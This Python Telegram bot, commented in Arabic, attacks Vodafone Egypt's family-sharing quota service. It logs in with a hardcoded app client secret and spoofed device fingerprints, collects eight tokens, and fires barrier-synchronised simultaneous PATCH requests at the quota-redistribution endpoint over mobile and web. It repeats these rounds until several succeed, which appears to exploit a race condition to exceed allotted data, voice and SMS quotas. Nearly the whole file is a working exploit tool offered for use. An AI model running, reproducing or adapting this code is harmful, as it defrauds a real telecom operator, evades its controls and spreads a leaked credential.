import os
import asyncio
import json
import random
import socket
import string
import threading
import time
from collections import deque

import requests
from requests.adapters import HTTPAdapter
import urllib3.util.connection as urllib3_cn
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ParseMode
from telegram.ext import (
    Application, CommandHandler, ConversationHandler, MessageHandler,
    CallbackQueryHandler, ContextTypes, filters
)

# ==================== إجبار IPv4 ====================
def _force_ipv4():
    urllib3_cn.allowed_gai_family = lambda: socket.AF_INET

_force_ipv4()

# ==================== الإعدادات ====================
BOT_TOKEN = os.getenv("BOT_TOKEN")
admin_env = os.getenv("ADMIN_ID", "")
try:
    ADMIN_IDS = [int(x.strip()) for x in admin_env.split(",") if x.strip()]
except ValueError:
    ADMIN_IDS = []

if not BOT_TOKEN:
    raise ValueError("❌ خطأ: لم يتم العثور على BOT_TOKEN في متغيرات البيئة.")
if not ADMIN_IDS:
    raise ValueError("❌ خطأ: لم يتم العثور على ADMIN_ID في متغيرات البيئة.")

print(f"✅ تم تحميل الإعدادات. الآيدي: {ADMIN_IDS}")

WAIT_SINGLE_SUCCESS = 15    # انتظار 15 ثانية عند نجاح رقم واحد
WAIT_AFTER_RESET_111 = 15   # انتظار 15 ثانية بعد إرجاعه لـ 1 1 1
WAIT_HALF_MINUTE = 15       # الانتظار بين الجولات العادية
TOKENS_TARGET = 8           # عدد التوكنات المطلوبة
NEED_SUCCESS = 2            # الحد الأدنى للنجاح المطلوب في الجولة
PRE_LAUNCH_WAIT = 5         # العد التنازلي قبل الضربة
REFRESH_EVERY_ROUNDS = 3    # تجديد التوكنات كل 3 محاولات

RESET_QUOTA_PRE = {'mi': '1', 'voice': '1', 'sms': '0'}
RESET_QUOTA_111 = {'mi': '1', 'voice': '1', 'sms': '1'}

# ==================== بصمات أجهزة مصرية ====================
EGYPT_DEVICE_PROFILES = [
    {"ua": "okhttp/4.12.0", "x-dev": "Xiaomi 25098RA98G", "ver": "2026.8.1.1", "build": "1198", "os": "16"},
    {"ua": "okhttp/4.11.0", "x-dev": "Samsung SM-A165F", "ver": "2025.11.1", "build": "1063", "os": "16"},
    {"ua": "okhttp/4.10.0", "x-dev": "Xiaomi Redmi Note 13", "ver": "2026.7.2", "build": "1182", "os": "15"},
    {"ua": "okhttp/4.11.0", "x-dev": "Samsung SM-A546E", "ver": "2026.6.4", "build": "1168", "os": "15"},
    {"ua": "okhttp/4.10.0", "x-dev": "Oppo CPH2557", "ver": "2026.5.1", "build": "1150", "os": "14"},
    {"ua": "okhttp/4.9.3", "x-dev": "Realme RMX3834", "ver": "2026.4.3", "build": "1141", "os": "14"},
    {"ua": "okhttp/4.12.0", "x-dev": "Samsung SM-A155F", "ver": "2026.3.8", "build": "1120", "os": "14"},
    {"ua": "okhttp/4.11.0", "x-dev": "Samsung SM-A245F", "ver": "2026.1.2", "build": "1092", "os": "13"},
]

def _random_hex(length: int = 16) -> str:
    return "".join(random.choices("0123456789abcdef", k=length))

def _random_digital_id(length: int = 13) -> str:
    chars = string.ascii_uppercase + string.digits
    return "".join(random.choices(chars, k=length))

def build_device_profile(idx: int, cycle_offset: int = 0) -> dict:
    base = EGYPT_DEVICE_PROFILES[(cycle_offset + idx) % len(EGYPT_DEVICE_PROFILES)]
    return {
        **base,
        "device_id": _random_hex(16),
        "digitalId": _random_digital_id(13),
    }

# ==================== الصلاحيات ====================
ALLOWED_USERS = list(ADMIN_IDS)
ALLOWED_FILE = "allowed_users.json"

STAGGER_MIN = 1.2
STAGGER_MAX = 2.8

LOGIN_URL     = "https://mobile.vodafone.com.eg/auth/realms/vf-realm/protocol/openid-connect/token"
MOBILE_CG_URL = "https://mobile.vodafone.com.eg/services/dxl/cg/customerGroupAPI/customerGroup"
WEB_CG_URL    = "https://web.vodafone.com.eg/services/dxl/cg/customerGroupAPI/customerGroup"

ASK_OWNER, ASK_PASSWORD, ASK_MEMBERS, ASK_QUOTA, ASK_RESET_FIRST = range(5)
USER_DATA = {}
ACTIVE_RUNS = {}

# ==================== أدوات ====================
def load_allowed():
    global ALLOWED_USERS
    try:
        with open(ALLOWED_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list):
            ALLOWED_USERS = sorted(list(set(ALLOWED_USERS + data)))
    except FileNotFoundError:
        save_allowed()
    except Exception as e:
        print("load allowed err:", e)

def save_allowed():
    try:
        with open(ALLOWED_FILE, "w", encoding="utf-8") as f:
            json.dump(ALLOWED_USERS, f, ensure_ascii=False, indent=2)
    except Exception as e:
        print("save allowed err:", e)

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def can_use(uid: int) -> bool:
    return is_admin(uid) or uid in ALLOWED_USERS

def build_tuned_session(pool_size=4):
    s = requests.Session()
    adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size, max_retries=0)
    s.mount("https://", adapter)
    s.mount("http://", adapter)
    return s

def sync_wait(target_mono, stop_event=None):
    while True:
        if stop_event and stop_event.is_set():
            return False
        remaining = target_mono - time.monotonic()
        if remaining <= 0:
            return True
        if remaining > 0.0025:
            time.sleep(min(remaining - 0.0015, 0.05))
        else:
            while time.monotonic() < target_mono:
                if stop_event and stop_event.is_set():
                    return False
            return True

def interruptible_sleep(seconds, stop_event, step=0.2):
    elapsed = 0.0
    while elapsed < seconds:
        if stop_event and stop_event.is_set():
            return False
        time.sleep(min(step, seconds - elapsed))
        elapsed += step
    return True

# ==================== LiveView ====================
class LiveView:
    def __init__(self, message, loop, max_lines=20):
        self.message = message
        self.loop = loop
        self.header = ""
        self.status = ""
        self.lines = deque(maxlen=max_lines)
        self.lock = threading.Lock()
        self._dirty = True
        self._final_state = None
        self._task = None
        self._last_text = None

    def set_header(self, text):
        with self.lock:
            self.header = text
            self._dirty = True

    def set_status(self, text):
        with self.lock:
            self.status = text
            self._dirty = True

    def log(self, text):
        with self.lock:
            self.lines.append(text)
            self._dirty = True

    def _render(self):
        with self.lock:
            parts = []
            if self.header:
                parts.append(self.header)
            if self.status:
                parts.append(self.status)
            if self.lines:
                parts.append("\n".join(self.lines))
            rendered = "\n\n".join(parts)
            return rendered[-3950:] if len(rendered) > 3950 else rendered

    def start(self):
        self._task = asyncio.run_coroutine_threadsafe(self._loop(), self.loop)

    def finalize(self, state):
        with self.lock:
            self._final_state = state
            self._dirty = True

    async def _loop(self):
        while True:
            await asyncio.sleep(1.0)
            with self.lock:
                dirty = self._dirty
                final_state = self._final_state
                self._dirty = False

            if not dirty and final_state is None:
                continue

            text = self._render()
            if text == self._last_text and final_state is None:
                continue
            self._last_text = text

            try:
                kb = None if final_state is not None else build_stop_keyboard()
                await self.message.edit_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
            except Exception as e:
                if "Message is not modified" not in str(e):
                    print("edit err:", e)

            if final_state is not None:
                return

# ==================== LOGIN & TOKENS ====================
def login_with_profile(msisdn, password, profile):
    headers = {
        'User-Agent': profile["ua"],
        'Accept': "application/json, text/plain, */*",
        'Accept-Encoding': "gzip",
        'silentLogin': "true",
        'clientId': "AnaVodafoneAndroid",
        'Accept-Language': "ar-EG",
        'x-agent-region': "EG",
        'x-agent-country': "EG",
        'x-agent-operatingsystem': profile["os"],
        'x-agent-device': profile["x-dev"],
        'x-agent-version': profile["ver"],
        'x-agent-build': profile["build"],
        'device-id': profile["device_id"],
        'digitalId': profile["digitalId"],
        'msisdn': msisdn,
    }
    payload = {
        'grant_type': 'password',
        'username': msisdn,
        'password': password,
        'client_secret': 'dca0pbLUWXVhXR266Gw1iT5rqwvvJQoN',
        'client_id': 'AnaVF'
    }
    sess = build_tuned_session(2)
    try:
        r = sess.post(LOGIN_URL, data=payload, headers=headers, timeout=25)
        r.raise_for_status()
        token = r.json().get('access_token')
        if not token:
            raise ValueError("Missing access_token")
        return token
    finally:
        sess.close()

def get_8_tokens(owner, password, log=print, stop_event=None, cycle_offset=0):
    tokens = []
    attempt_idx = 0
    consecutive_failures = 0

    while len(tokens) < TOKENS_TARGET:
        if stop_event and stop_event.is_set():
            break

        profile = build_device_profile(attempt_idx, cycle_offset=cycle_offset)
        attempt_idx += 1
        needed = len(tokens) + 1

        log(f"🔑 جلب توكن ({needed}/{TOKENS_TARGET}) عبر {profile['x-dev']}...")

        tok = None
        try:
            tok = login_with_profile(owner, password, profile)
        except Exception:
            tok = None

        if tok:
            tokens.append({"token": tok, "profile": profile})
            consecutive_failures = 0
            log(f"✅ توكن ({len(tokens)}/{TOKENS_TARGET}) جاهز ({profile['x-dev']})")
        else:
            consecutive_failures += 1
            log(f"❌ فشل {profile['x-dev']} — جاري إكمال المحاولات...")

        if len(tokens) >= TOKENS_TARGET or (stop_event and stop_event.is_set()):
            break

        backoff = min(2.0 + (consecutive_failures * 1.2), 10.0) if not tok else random.uniform(STAGGER_MIN, STAGGER_MAX)
        if not interruptible_sleep(backoff, stop_event, step=0.2):
            break

    return tokens

# ==================== PAYLOADS & HEADERS ====================
def build_redistribute_payload(owner, member, mi, voice, sms):
    return {
        "category": [{"listHierarchyId": "TemplateID", "value": "880"}],
        "createdBy": {"value": "MobileApp"},
        "parts": {
            "characteristicsValue": {"characteristicsValue": [
                {"characteristicName": "MI", "value": str(mi)},
                {"characteristicName": "Voice", "value": str(voice)},
                {"characteristicName": "SMS", "value": str(sms)}
            ]},
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": owner}], "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": member}], "type": "Member"}
            ]
        },
        "type": "QuotaRedistribution"
    }

def build_headers(source_type, token_info, owner):
    token = token_info["token"]
    profile = token_info["profile"]
    if source_type == 'mobile':
        h = {
            'User-Agent': profile["ua"],
            'Connection': "Keep-Alive",
            'Accept': "application/json",
            'Accept-Encoding': "gzip",
            'api-version': "v2",
            'device-id': profile["device_id"],
            'digitalId': profile["digitalId"],
            'x-agent-operatingsystem': profile["os"],
            'clientId': "AnaVodafoneAndroid",
            'x-agent-device': profile["x-dev"],
            'x-agent-version': profile["ver"],
            'x-agent-build': profile["build"],
            'Accept-Language': "ar-EG",
            'x-agent-region': "EG",
            'x-agent-country': "EG",
            'Content-Type': "application/json; charset=UTF-8",
            'Authorization': f'Bearer {token}',
            'msisdn': owner
        }
        return h, MOBILE_CG_URL, None, f"📱 {profile['x-dev']}"
    else:
        h = {
            'Accept': 'application/json',
            'Accept-Language': 'ar-EG,ar;q=0.9',
            'Content-Type': 'application/json',
            'Origin': 'https://web.vodafone.com.eg',
            'Referer': 'https://web.vodafone.com.eg/spa/familySharing',
            'User-Agent': 'Mozilla/5.0 (Linux; Android 15; SM-A165F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36',
            'clientId': 'WebsiteConsumer',
            'api-version': 'v2',
            'Authorization': f'Bearer {token}',
            'msisdn': owner
        }
        cookies = {'GUEST_LANGUAGE_ID': 'ar_EG', 'firstLogin': 'true', 'msisdn': owner, 'countryCode': 'EG'}
        return h, WEB_CG_URL, cookies, "🌐 ويب (مصر)"

# ==================== INSTANT RESET FOR MEMBERS ====================
def reset_members_burst(owner, members, quota_vals, tokens, stop_event, log, label="تنزيل"):
    if not members:
        return True

    log(f"⚡ تجهيز {label} لـ {len(members)} عضو إلى ({quota_vals['mi']}م | {quota_vals['voice']}د | {quota_vals['sms']}ر) في نفس الملي ثانية...")
    prepared_items = []

    for idx, member in enumerate(members):
        if stop_event and stop_event.is_set():
            for item in prepared_items:
                item[4].close()
            return False

        tok_info = tokens[idx % len(tokens)]
        src = 'mobile' if idx % 2 == 0 else 'web'
        headers, url, cookies, platform = build_headers(src, tok_info, owner)
        payload_json = json.dumps(
            build_redistribute_payload(
                owner, member, quota_vals['mi'], quota_vals['voice'], quota_vals['sms']
            ),
            separators=(",", ":")
        )

        sess = build_tuned_session(2)
        req = requests.Request("PATCH", url, data=payload_json, headers=headers, cookies=cookies)
        prepared = sess.prepare_request(req)
        prepared_items.append((idx, member, platform, sess, prepared))

    n_shots = len(prepared_items)
    barrier = threading.Barrier(n_shots)
    launch_mono = time.monotonic() + 0.05
    results = []
    results_lock = threading.Lock()

    def worker(idx, member, platform, sess, prepared):
        try:
            barrier.wait(timeout=5)
        except threading.BrokenBarrierError:
            pass

        if not sync_wait(launch_mono, stop_event) or (stop_event and stop_event.is_set()):
            sess.close()
            return

        try:
            r = sess.send(prepared, timeout=25)
            res = {
                'idx': idx,
                'member': member,
                'platform': platform,
                'ok': r.status_code in (200, 201),
                'code': r.status_code
            }
        except Exception:
            res = {
                'idx': idx,
                'member': member,
                'platform': platform,
                'ok': False,
                'code': None
            }
        finally:
            sess.close()

        with results_lock:
            results.append(res)

    log("🚀 إطلاق التنزيل الفوري الآن!")
    threads = [threading.Thread(target=worker, args=item, daemon=True) for item in prepared_items]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=30)

    results.sort(key=lambda x: x['idx'])
    for r in results:
        mark = "✅" if r['ok'] else "❌"
        code_txt = f" ({r['code']})" if r.get('code') else ""
        log(f"📉 {mark} {r['member']} [{r['platform']}]{code_txt}")

    ok_count = sum(1 for r in results if r['ok'])
    log(f"⚡ انتهى {label}: نجح {ok_count}/{n_shots}.")
    return not (stop_event and stop_event.is_set())

# ==================== THE 8-SHOT BURST ROUND ====================
def launch_8_requests(owner, members, quota_data, tokens, stop_event, log):
    if len(tokens) < TOKENS_TARGET:
        log("⚠️ مفيش 8 توكنات جاهزة!")
        return 0, []

    log("🛠️ جاري تجهيز الـ 8 طلبات (4 ويب + 4 أبلكيشن)...")
    prepared_items = []

    for i in range(TOKENS_TARGET):
        if stop_event and stop_event.is_set():
            for item in prepared_items:
                item[5].close()
            return 0, []
        src = 'mobile' if i % 2 == 0 else 'web'
        tok_info = tokens[i]
        member = members[i % len(members)]
        headers, url, cookies, platform = build_headers(src, tok_info, owner)
        payload_json = json.dumps(
            build_redistribute_payload(owner, member, quota_data['mi'], quota_data['voice'], quota_data['sms']),
            separators=(",", ":")
        )

        session = build_tuned_session(2)
        req = requests.Request("PATCH", url, data=payload_json, headers=headers, cookies=cookies)
        prepared = session.prepare_request(req)
        prepared_items.append((i, src, tok_info, member, platform, session, prepared))

    log(f"⏳ انتظار {PRE_LAUNCH_WAIT} ثواني قبل إطلاق النار...")
    for sec in range(PRE_LAUNCH_WAIT, 0, -1):
        if stop_event and stop_event.is_set():
            for item in prepared_items:
                item[5].close()
            return 0, []
        log(f"⏱️ {sec}...")
        if not interruptible_sleep(1.0, stop_event, step=0.1):
            for item in prepared_items:
                item[5].close()
            return 0, []

    log("🚀 إطلاق الـ 8 طلبات الآن في نفس اللحظة!")

    barrier = threading.Barrier(TOKENS_TARGET)
    launch_mono = time.monotonic() + 0.1
    results, results_lock = [], threading.Lock()

    def worker(i, src, tok_info, member, platform, session, prepared):
        try:
            barrier.wait(timeout=5)
        except threading.BrokenBarrierError:
            pass
        if not sync_wait(launch_mono, stop_event) or (stop_event and stop_event.is_set()):
            session.close()
            return
        try:
            r = session.send(prepared, timeout=25)
            res = {
                'idx': i,
                'ok': r.status_code in (200, 201),
                'code': r.status_code,
                'member': member,
                'platform': platform
            }
        except Exception:
            res = {'idx': i, 'ok': False, 'code': None, 'member': member, 'platform': platform}
        finally:
            session.close()
        with results_lock:
            results.append(res)

    threads = [threading.Thread(target=worker, args=p, daemon=True) for p in prepared_items]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=32)

    results.sort(key=lambda x: x['idx'])
    successes = [r for r in results if r['ok']]
    for r in results:
        mark = "✅" if r['ok'] else "❌"
        code_txt = f" ({r['code']})" if r.get('code') else ""
        log(f"{mark} {r['platform']} -> {r['member']}{code_txt}")

    log(f"📊 نتيجة الضربة: نجح {len(successes)} من {TOKENS_TARGET} طلبات.")
    return len(successes), successes

# ==================== ENGINE ====================
def run_engine(owner, password, members, quota_data, reset_first, view: LiveView, stop_event):
    def log(m):
        view.log(m)

    refresh_cycle = 0
    view.set_status(f"⏳ جاري تجميع {TOKENS_TARGET} توكنات...")
    log(f"🔑 بدء تجميع {TOKENS_TARGET} توكنات (مستمر حتى الاكتمال أو الإيقاف)...")
    tokens = get_8_tokens(owner, password, log=log, stop_event=stop_event, cycle_offset=0)

    if stop_event.is_set():
        view.set_status("🛑 *تم الإيقاف*")
        view.finalize('stopped')
        return

    log(f"✅ اكتملت الـ {TOKENS_TARGET} توكنات بنجاح!")

    if reset_first:
        view.set_status("⚡ تنزيل نسبة الأعضاء إلى (1, 1, 0) في نفس الملي ثانية...")
        if not reset_members_burst(owner, members, RESET_QUOTA_PRE, tokens, stop_event, log, label="تنزيل مبدئي"):
            view.set_status("🛑 *تم الإيقاف*")
            view.finalize('stopped')
            return

    round_no = 0
    rounds_with_current_tokens = 0

    while not stop_event.is_set():
        if rounds_with_current_tokens >= REFRESH_EVERY_ROUNDS:
            refresh_cycle += 1
            log(f"🔄 مضت {REFRESH_EVERY_ROUNDS} محاولات — جاري تجديد الـ {TOKENS_TARGET} توكنات...")
            new_tokens = get_8_tokens(
                owner, password, log=log, stop_event=stop_event,
                cycle_offset=refresh_cycle * TOKENS_TARGET
            )
            if stop_event.is_set():
                view.set_status("🛑 *تم الإيقاف*")
                view.finalize('stopped')
                return
            if len(new_tokens) >= TOKENS_TARGET:
                tokens = new_tokens
                rounds_with_current_tokens = 0
                log("✅ تم تجديد جميع التوكنات بنجاح!")

        round_no += 1
        rounds_with_current_tokens += 1
        view.set_status(f"🚀 الجولة #{round_no} قيد التنفيذ (الهدف: {NEED_SUCCESS} نجاح)")
        log(f"▶️ بدء الجولة #{round_no}")

        success_count, successes = launch_8_requests(owner, members, quota_data, tokens, stop_event, log)

        if stop_event.is_set():
            break

        if success_count >= NEED_SUCCESS:
            log(f"🎯 تحقق المطلوب: نجح {success_count}/{TOKENS_TARGET} (المطلوب {NEED_SUCCESS} فأكثر).")
            view.set_status(f"✅ *تم تحقيق الهدف ({success_count}/{TOKENS_TARGET}) في الجولة #{round_no}*")
            view.finalize('done')
            return

        if success_count == 1:
            log(f"1️⃣ نجح رقم واحد فقط — انتظار {WAIT_SINGLE_SUCCESS} ثانية ثم إرجاعه إلى (1, 1, 1)...")
            view.set_status(f"⏳ انتظار {WAIT_SINGLE_SUCCESS} ثانية قبل الإرجاع لـ (1,1,1)")
            if not interruptible_sleep(WAIT_SINGLE_SUCCESS, stop_event):
                break

            succeeded_members = list(dict.fromkeys(s['member'] for s in successes)) or members
            if not reset_members_burst(owner, succeeded_members, RESET_QUOTA_111, tokens, stop_event, log, label="إرجاع (1,1,1)"):
                break

            log(f"⏳ انتظار {WAIT_AFTER_RESET_111} ثانية بعد الإرجاع لـ (1, 1, 1) قبل بدء المحاولة التالية...")
            view.set_status(f"⏳ انتظار {WAIT_AFTER_RESET_111} ثانية قبل الجولة #{round_no + 1}")
            if not interruptible_sleep(WAIT_AFTER_RESET_111, stop_event):
                break
            continue

        log(f"⚠️ نجح {success_count} فقط (الأقل المطلوب {NEED_SUCCESS}) — انتظار {WAIT_HALF_MINUTE} ثانية للمحاولة التالية...")
        view.set_status(f"⏳ انتظار {WAIT_HALF_MINUTE} ثانية قبل الجولة #{round_no + 1}")
        if not interruptible_sleep(WAIT_HALF_MINUTE, stop_event):
            break

    view.set_status("🛑 *تم الإيقاف*")
    view.finalize('stopped')

# ==================== BOT INTERFACE ====================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not can_use(update.effective_user.id):
        await update.message.reply_text(f"❌ مش مسموحلك.\nID: {update.effective_user.id}")
        return
    await update.message.reply_text("أهلاً 👋\n• /run — بدء تقسيم الكوتا (هدف ≥ 2 نجاح)")

async def run_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not can_use(update.effective_user.id):
        return ConversationHandler.END
    await update.message.reply_text("ابعتلي رقم الأونر:")
    return ASK_OWNER

async def got_owner(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id] = {'owner': update.message.text.strip()}
    await update.message.reply_text("ابعتلي كلمة السر:")
    return ASK_PASSWORD

async def got_password(update: Update, context: ContextTypes.DEFAULT_TYPE):
    USER_DATA[update.effective_user.id]['password'] = update.message.text.strip()
    try:
        await update.message.delete()
    except Exception:
        pass
    await update.message.reply_text("ابعتلي أرقام الأعضاء (كل رقم في سطر):")
    return ASK_MEMBERS

async def got_members(update: Update, context: ContextTypes.DEFAULT_TYPE):
    members = [line.strip() for line in update.message.text.strip().splitlines() if line.strip()]
    if len(members) < 1:
        await update.message.reply_text("❌ محتاج رقم واحد على الأقل.")
        return ASK_MEMBERS
    USER_DATA[update.effective_user.id]['members'] = members
    await update.message.reply_text("ادخل الكوتا (MI Voice SMS) مفصولين بمسافة:")
    return ASK_QUOTA

def build_reset_choice_keyboard():
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("📉 نعم، نزّل لـ (1, 1, 0) الأول", callback_data="reset_yes"),
            InlineKeyboardButton("▶️ لا، ابدأ مباشرة", callback_data="reset_no"),
        ]
    ])

async def got_quota(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text.strip().split()
    if len(text) != 3:
        await update.message.reply_text("❌ لازم 3 أرقام (MI Voice SMS).")
        return ASK_QUOTA

    uid = update.effective_user.id
    USER_DATA[uid]['quota'] = {'mi': text[0], 'voice': text[1], 'sms': text[2]}
    await update.message.reply_text(
        "هل تريد تنزيل نسبة الأعضاء إلى `(1م | 1د | 0ر)` قبل البدء بنفس فكرة التقسيم؟",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=build_reset_choice_keyboard()
    )
    return ASK_RESET_FIRST

async def got_reset_choice(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    reset_first = (q.data == "reset_yes")

    uid = q.from_user.id
    prev_ev = ACTIVE_RUNS.get(uid)
    if prev_ev:
        prev_ev.set()

    data = USER_DATA.get(uid, {})
    quota = data.get('quota', {'mi': '0', 'voice': '0', 'sms': '0'})
    stop_event = threading.Event()
    ACTIVE_RUNS[uid] = stop_event
    context.user_data['stop_event'] = stop_event
    loop = asyncio.get_running_loop()

    try:
        await q.message.edit_text(
            f"🚀 جاري التجهيز... (تنزيل النسبة أولاً: {'نعم' if reset_first else 'لا'})",
            reply_markup=build_stop_keyboard()
        )
        msg = q.message
    except Exception:
        msg = await q.message.reply_text("🚀 جاري التجهيز...", reply_markup=build_stop_keyboard())

    view = LiveView(msg, loop, 20)
    view.set_header(
        f"👤 الأونر: `{data['owner']}`\n"
        f"👥 الأعضاء: `{len(data['members'])}`\n"
        f"📦 الكوتا: {quota['mi']}م | {quota['voice']}د | {quota['sms']}ر\n"
        f"📉 تنزيل لـ (1,1,0) أولاً: `{'نعم' if reset_first else 'لا'}`\n"
        f"🎯 شرط التوقف للنجاح: ≥ {NEED_SUCCESS} طلبات"
    )
    view.set_status("⏳ جاري التنفيذ...")
    view.start()

    t = threading.Thread(
        target=run_engine,
        args=(
            data['owner'],
            data['password'],
            data['members'],
            quota,
            reset_first,
            view,
            stop_event
        ),
        daemon=True
    )
    t.start()

    return ConversationHandler.END

def build_stop_keyboard():
    return InlineKeyboardMarkup([[InlineKeyboardButton("🛑 إيقاف", callback_data="stop_process")]])

async def stop_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer("جاري الإيقاف...")
    ev = context.user_data.get('stop_event') or ACTIVE_RUNS.get(q.from_user.id)
    if ev:
        ev.set()

async def cancel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    return ConversationHandler.END

def main():
    load_allowed()
    app = Application.builder().token(BOT_TOKEN).build()
    conv = ConversationHandler(
        entry_points=[CommandHandler("run", run_cmd)],
        states={
            ASK_OWNER: [MessageHandler(filters.TEXT & ~filters.COMMAND, got_owner)],
            ASK_PASSWORD: [MessageHandler(filters.TEXT & ~filters.COMMAND, got_password)],
            ASK_MEMBERS: [MessageHandler(filters.TEXT & ~filters.COMMAND, got_members)],
            ASK_QUOTA: [MessageHandler(filters.TEXT & ~filters.COMMAND, got_quota)],
            ASK_RESET_FIRST: [CallbackQueryHandler(got_reset_choice, pattern="^reset_(yes|no)$")],
        },
        fallbacks=[CommandHandler("cancel", cancel_cmd)],
    )
    app.add_handler(CommandHandler("start", start))
    app.add_handler(conv)
    app.add_handler(CallbackQueryHandler(stop_callback, pattern="^stop_process$"))

    print("🤖 البوت شغال...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
